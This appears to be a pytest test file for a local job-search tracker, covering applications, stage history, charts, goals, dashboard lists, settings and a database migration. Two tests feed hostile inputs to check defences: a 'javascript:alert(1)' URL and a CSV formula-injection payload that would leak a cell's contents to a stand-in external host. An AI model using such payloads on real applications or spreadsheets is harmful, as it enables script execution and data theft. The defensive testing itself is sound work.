# SPDX-License-Identifier: AGPL-3.0-or-later
"""Job-search data: applications, stages, chart, goals, dates, dashboard lists,
settings, profile, language before login, test-build expiry and the migration."""

import os
from datetime import date, timedelta

import pytest

from jobs_core import build_info, store
from jobs_core.db import Database

from test_api import setup

D = lambda days_ago: (date.today() - timedelta(days=days_ago)).isoformat()


@pytest.fixture
def app_client(client):
    setup(client, "password")
    return client


def new_app(c, **kw):
    r = c.post("/api/applications", json={"company": "Acme", "role": "Analyst", **kw})
    assert r.status_code == 200, r.text
    return r.json()


def stage(c, app_id, st, day=None, reason=""):
    r = c.post(f"/api/applications/{app_id}/stage", json={"stage": st, "day": day, "close_reason": reason})
    assert r.status_code == 200, r.text
    return r.json()


# -- access ---------------------------------------------------------------------

def test_data_needs_unlock(client):
    assert client.get("/api/applications").status_code == 423
    setup(client, "password")
    client.post("/api/lock", json={})
    assert client.get("/api/dashboard").status_code == 423


def test_language_and_window_can_be_set_before_login(client, capsys):
    assert client.get("/api/prefs").json() == {"language": None, "window": "fullscreen", "lettering": "pixel", "text_size": "normal"}
    assert client.put("/api/prefs", json={"language": "pt-PT"}).json() == {"language": "pt-PT", "window": "fullscreen", "lettering": "pixel", "text_size": "normal"}
    assert capsys.readouterr().out == ""  # no window change, nothing told to the shell
    assert client.put("/api/prefs", json={"window": "maximized"}).json()["window"] == "maximized"
    assert '{"event": "window", "mode": "maximized"}' in capsys.readouterr().out
    assert client.get("/api/prefs").json() == {"language": "pt-PT", "window": "maximized", "lettering": "pixel", "text_size": "normal"}
    assert client.put("/api/prefs", json={"text_size": "larger"}).json()["text_size"] == "larger"   # bigger text, before login too
    assert client.put("/api/prefs", json={"text_size": "huge"}).status_code >= 400
    for bad in [{"language": "xx"}, {"window": "tiny"}]:
        assert client.put("/api/prefs", json=bad).status_code == 400


# -- applications -------------------------------------------------------------------

def test_application_create_update_delete(app_client):
    c = app_client
    a = new_app(c, url="https://jobs.example/1", work_type="hybrid", deadline=D(-5))
    assert a["stage"] == "lead" and a["events"] == []
    a = c.patch(f"/api/applications/{a['id']}", json={"notes": "Ask about shifts", "stage": "offer"}).json()
    assert a["notes"] == "Ask about shifts" and a["stage"] == "lead"  # stage only changes through /stage
    assert [x["id"] for x in c.get("/api/applications?stage=lead").json()] == [a["id"]]
    assert c.delete(f"/api/applications/{a['id']}").status_code == 200
    assert c.get(f"/api/applications/{a['id']}").status_code == 404


@pytest.mark.parametrize("bad", [{"url": "javascript:alert(1)"}, {"deadline": "25/11/2026"},
                                 {"work_type": "mars"}, {"notes": "x" * 20_001}])
def test_application_input_is_checked(app_client, bad):
    r = app_client.post("/api/applications", json={"company": "Acme", **bad})
    assert r.status_code == 400


def test_stages_write_events_and_close_needs_reason(app_client):
    c = app_client
    a = new_app(c)
    stage(c, a["id"], "saved")
    stage(c, a["id"], "applied", D(10))
    a = stage(c, a["id"], "replied", D(3))
    assert [e["kind"] for e in a["events"]] == ["applied", "replied"]
    assert c.post(f"/api/applications/{a['id']}/stage", json={"stage": "closed"}).status_code == 400
    a = stage(c, a["id"], "closed", D(1), "rejected")
    assert a["close_reason"] == "rejected" and a["events"][-1]["kind"] == "closed_rejected"


# -- chart ----------------------------------------------------------------------------

def test_chart_counts_by_week_and_month_and_fixes(app_client):
    c = app_client
    today = date.today()
    monday = store.week_start(today)
    a = new_app(c)
    stage(c, a["id"], "applied", monday.isoformat())
    b = new_app(c)
    b = stage(c, b["id"], "applied", (monday - timedelta(days=1)).isoformat())  # Sunday: last week
    stage(c, b["id"], "closed", monday.isoformat(), "rejected")
    s = c.get("/api/stats?period=weeks&count=8").json()
    assert len(s["buckets"]) == 8 and s["buckets"][-1]["start"] == monday.isoformat()
    assert s["buckets"][-1]["applied"] == 1 and s["buckets"][-2]["applied"] == 1
    assert s["buckets"][-1]["rejected"] == 1 and s["totals"]["applied"] == 2
    assert s["best"] == 7  # a tie goes to the latest week
    m = c.get("/api/stats?period=months&count=3").json()
    assert m["buckets"][-1]["start"] == today.replace(day=1).isoformat()
    # A wrong event is removed, and the chart follows.
    wrong = next(e for e in c.get(f"/api/applications/{a['id']}").json()["events"] if e["kind"] == "applied")
    c.delete(f"/api/events/{wrong['id']}")
    assert c.get("/api/stats").json()["buckets"][-1]["applied"] == 0
    assert c.get("/api/stats?period=days").status_code == 400


def test_steps_in_the_future_or_long_ago_are_refused(app_client):
    """A mistyped year (2062, 1926) was saved and the dashboard said "week 5219 of your search"."""
    a = new_app(app_client)
    for day in (D(-3), "2062-12-04", "1926-12-02"):
        r = app_client.post(f"/api/applications/{a['id']}/stage", json={"stage": "applied", "day": day})
        assert r.status_code == 400, day
    assert app_client.get("/api/stats").json()["totals"]["applied"] == 0
    stage(app_client, a["id"], "applied", D(3))
    ev = app_client.get(f"/api/applications/{a['id']}").json()["events"][0]
    assert app_client.patch(f"/api/events/{ev['id']}", json={"day": ""}).status_code == 400   # emptied: not "today"


# -- dashboard lists ------------------------------------------------------------------------

def test_needs_you_your_call_coming_up_and_tiles(app_client):
    c = app_client
    lead = new_app(c, company="Lead Co", deadline=D(-10))
    due = new_app(c, company="Due Co")
    stage(c, due["id"], "applied", D(20))
    c.patch(f"/api/applications/{due['id']}", json={"next_step": "Call back", "next_step_date": D(2)})
    quiet = new_app(c, company="Quiet Co")
    stage(c, quiet["id"], "applied", D(12))
    fresh = new_app(c, company="Fresh Co")
    stage(c, fresh["id"], "applied", D(2))
    talk = new_app(c, company="Talk Co")
    stage(c, talk["id"], "interview", D(1))
    c.patch(f"/api/applications/{talk['id']}", json={"next_step": "Interview", "next_step_date": D(-2)})
    c.post("/api/dates", json={"title": "Exam", "day": D(-17)})
    c.post("/api/dates", json={"title": "Old", "day": D(5)})

    d = c.get("/api/dashboard").json()
    assert [(x["company"], x["kind"]) for x in d["needs_you"]] == [("Quiet Co", "silent"), ("Due Co", "due")]
    assert d["needs_you"][0]["quiet_days"] == 12 and d["needs_you"][1]["late_days"] == 2
    assert [x["company"] for x in d["your_call"]] == ["Lead Co"]
    assert [(x["kind"], x.get("company") or x["title"]) for x in d["coming_up"]] == [
        ("next_step", "Talk Co"), ("deadline", "Lead Co"), ("date", "Exam")]
    # The job moved straight to Interview counts as a reply (it counted none), if that day is in this month.
    answered = int(D(1)[:7] == date.today().isoformat()[:7])
    assert d["tiles"] == {"your_move": 3, "waiting": 3, "in_conversation": 1, "replies_this_month": answered}
    assert d["search_week"] >= 3

    c.put("/api/settings", json={"silence_days": 15})
    assert [x["company"] for x in c.get("/api/dashboard").json()["needs_you"]] == ["Due Co"]


# -- goals and dates ----------------------------------------------------------------------------

def test_goals_count_this_week_only(app_client):
    c = app_client
    monday = store.week_start(date.today())
    apps = c.post("/api/goals", json={"name": "Applications", "target": 10, "counts": "applications"}).json()
    study = c.post("/api/goals", json={"name": "Study", "unit": "h", "target": 6}).json()
    a = new_app(c)
    stage(c, a["id"], "applied", monday.isoformat())
    b = new_app(c)
    stage(c, b["id"], "applied", (monday - timedelta(days=1)).isoformat())
    c.post(f"/api/goals/{study['id']}/log", json={"amount": 1.5})
    c.post(f"/api/goals/{study['id']}/log", json={"amount": 2, "day": (monday - timedelta(days=2)).isoformat()})
    goals = {g["name"]: g for g in c.get("/api/goals").json()}
    assert goals["Applications"]["done"] == 1 and goals["Study"]["done"] == 1.5
    assert c.post(f"/api/goals/{apps['id']}/log", json={"amount": 1}).status_code == 400
    assert c.post("/api/goals", json={"name": "", "target": 3}).status_code == 400
    assert c.patch(f"/api/goals/{study['id']}", json={"target": 8}).json()["target"] == 8
    assert c.delete(f"/api/goals/{study['id']}").status_code == 200


def test_own_dates(app_client):
    c = app_client
    assert c.post("/api/dates", json={"title": "Exam"}).status_code == 400
    d = c.post("/api/dates", json={"title": "Exam", "day": D(-17)}).json()
    assert c.get("/api/dates").json()[0]["title"] == "Exam"
    assert c.delete(f"/api/dates/{d['id']}").status_code == 200


# -- settings and profile ---------------------------------------------------------------------

def test_settings_are_checked(app_client):
    c = app_client
    s = c.get("/api/settings").json()
    assert s["animation"] == "every" and s["silence_days"] == 7 and s["close_days"] == 21
    assert c.put("/api/settings", json={"animation": "off", "language": "pt-PT"}).json()["animation"] == "off"
    for bad in [{"animation": "sometimes"}, {"silence_days": 1}, {"silence_days": True}, {"evil": 1}]:
        assert c.put("/api/settings", json=bad).status_code == 400


def test_profile_keeps_known_fields_only(app_client):
    c = app_client
    p = c.put("/api/profile", json={"name": "Alex", "skills": ["SIEM", " ", "Python"], "hack": "x",
                                    "languages": [{"name": "Portuguese", "level": "native"}]}).json()
    assert p == {"name": "Alex", "skills": ["SIEM", "Python"], "languages": [{"name": "Portuguese", "level": "native"}]}
    assert c.put("/api/profile", json={"skills": "SIEM"}).status_code == 400


# -- builds never stop -----------------------------------------------------------------------------

def test_no_build_has_a_time_limit(client, monkeypatch):
    """Test builds used to stop after 30 days (then only the data export worked). Since Dec 2026
    no build has a time limit, also one made long ago with the old "days" fact in it."""
    setup(client, "password")
    monkeypatch.setattr(build_info, "load", lambda: {"built": "2025-01-02T10:00:00+00:00", "test_build": True, "days": 30})
    st = client.get("/api/status").json()
    assert st["build"] == {"test_build": True, "built": "2025-01-02", "version": st["build"]["version"]}
    assert client.get("/api/applications").status_code == 200


def test_build_info_states(monkeypatch):
    monkeypatch.setattr(build_info, "load", lambda: {})
    assert build_info.info() == {"test_build": False, "built": None}
    monkeypatch.setattr(build_info, "load", lambda: {"built": "2026-12-08T10:00:00+00:00", "test_build": False})
    assert build_info.info() == {"test_build": False, "built": "2026-12-08"}


def test_setup_works_on_an_old_test_build(client, monkeypatch):
    monkeypatch.setattr(build_info, "load", lambda: {"built": "2020-01-01T00:00:00+00:00", "test_build": True})
    r = client.post("/api/setup/begin", json={"login_mode": "password", "password": "correct horse battery"})
    assert r.status_code == 200


# -- migration ------------------------------------------------------------------------------------

def test_milestone_0_database_is_upgraded(tmp_path):
    import sqlcipher3

    key = os.urandom(32)
    path = tmp_path / "old.db"
    conn = sqlcipher3.connect(str(path))
    conn.execute(f"PRAGMA key = \"x'{key.hex()}'\"")
    conn.executescript("CREATE TABLE settings (key TEXT PRIMARY KEY, value TEXT NOT NULL);"
                       "INSERT INTO settings VALUES ('schema_version', '1'), ('login_mode', 'password');")
    conn.commit()
    conn.close()
    db = Database(path, key)
    from jobs_core.db import SCHEMA_VERSION
    assert db.get("schema_version") == str(SCHEMA_VERSION) and db.get("login_mode") == "password"
    assert db.rows("SELECT * FROM ad_reads") == [] and db.rows("SELECT * FROM ai_usage") == []
    assert store.create_application(db, {"company": "Acme"}, "applied")["events"][0]["kind"] == "applied"
    db.close()


def test_lettering_preference_is_kept_before_login(client):
    assert client.get("/api/prefs").json()["lettering"] == "pixel"          # the default
    assert client.put("/api/prefs", json={"lettering": "comic"}).status_code == 400
    assert client.put("/api/prefs", json={"lettering": "legible"}).json()["lettering"] == "legible"
    assert client.get("/api/prefs").json()["lettering"] == "legible"        # no login needed


def test_exported_table_cells_cannot_run_as_formulas():
    from jobs_core import export
    apps = [{"id": 1, "stage": "saved", "close_reason": "", "company": "=HYPERLINK(\"http://x.example/?\"&A1)",
             "role": "@SUM(1)", "notes": "-2+3", "url": "https://ok.example", "events": [],
             "created_at": "", "updated_at": ""}]
    text = export.applications_csv(apps)
    assert "'=HYPERLINK" in text and "'@SUM" in text and "'-2+3" in text and ",https://ok.example," in text


def test_a_job_moved_straight_to_interview_counts_as_a_reply(tmp_path):
    """Applied -> Interview counted no reply in the chart, the tiles or the weekly review."""
    import os
    from jobs_core import store, wellbeing
    from jobs_core.db import Database
    db = Database(str(tmp_path / "t.db"), os.urandom(32))
    a = store.create_application(db, {"company": "Lusotech", "role": "SOC"})
    store.set_stage(db, a["id"], "applied", date.today().isoformat())
    store.set_stage(db, a["id"], "interview", date.today().isoformat())
    b = store.create_application(db, {"company": "Minhotec", "role": "SOC"})
    for st in ("applied", "replied", "interview"):          # a reply, then an interview: still one reply
        store.set_stage(db, b["id"], st, date.today().isoformat())
    assert store.stats(db)["totals"]["replied"] == 2
    assert wellbeing.review(db)["counts"]["replied"] == 2


def test_stage_moves_can_be_undone_and_silent_jobs_closed_at_once(app_client):
    client = app_client
    """No Undo for a stage moved by hand; closing many silent jobs was one click each."""
    ids = [client.post("/api/applications", json={"company": c, "role": "SOC"}).json()["id"] for c in ("A", "B", "C")]
    for i in ids:
        client.post(f"/api/applications/{i}/stage", json={"stage": "applied", "day": D(30)})
    moved = client.post(f"/api/applications/{ids[0]}/stage", json={"stage": "interview"}).json()
    assert moved["stage"] == "interview" and moved["undo"]["stage"] == "applied"
    assert client.post("/api/applications/undo-moves", json={"moves": [moved["undo"]]}).json() == {"undone": 1}
    back = client.get(f"/api/applications/{ids[0]}").json()
    assert back["stage"] == "applied" and [e["kind"] for e in back["events"]] == ["applied"]   # the interview step is gone
    res = client.post("/api/applications/close-silent", json={"ids": ids}).json()
    assert res["closed"] == 3 and all(client.get(f"/api/applications/{i}").json()["close_reason"] == "no_reply" for i in ids)
    client.post("/api/applications/undo-moves", json={"moves": res["undo"]})
    assert all(client.get(f"/api/applications/{i}").json()["stage"] == "applied" for i in ids)
    assert client.post("/api/applications/undo-moves", json={"moves": "x"}).status_code == 400
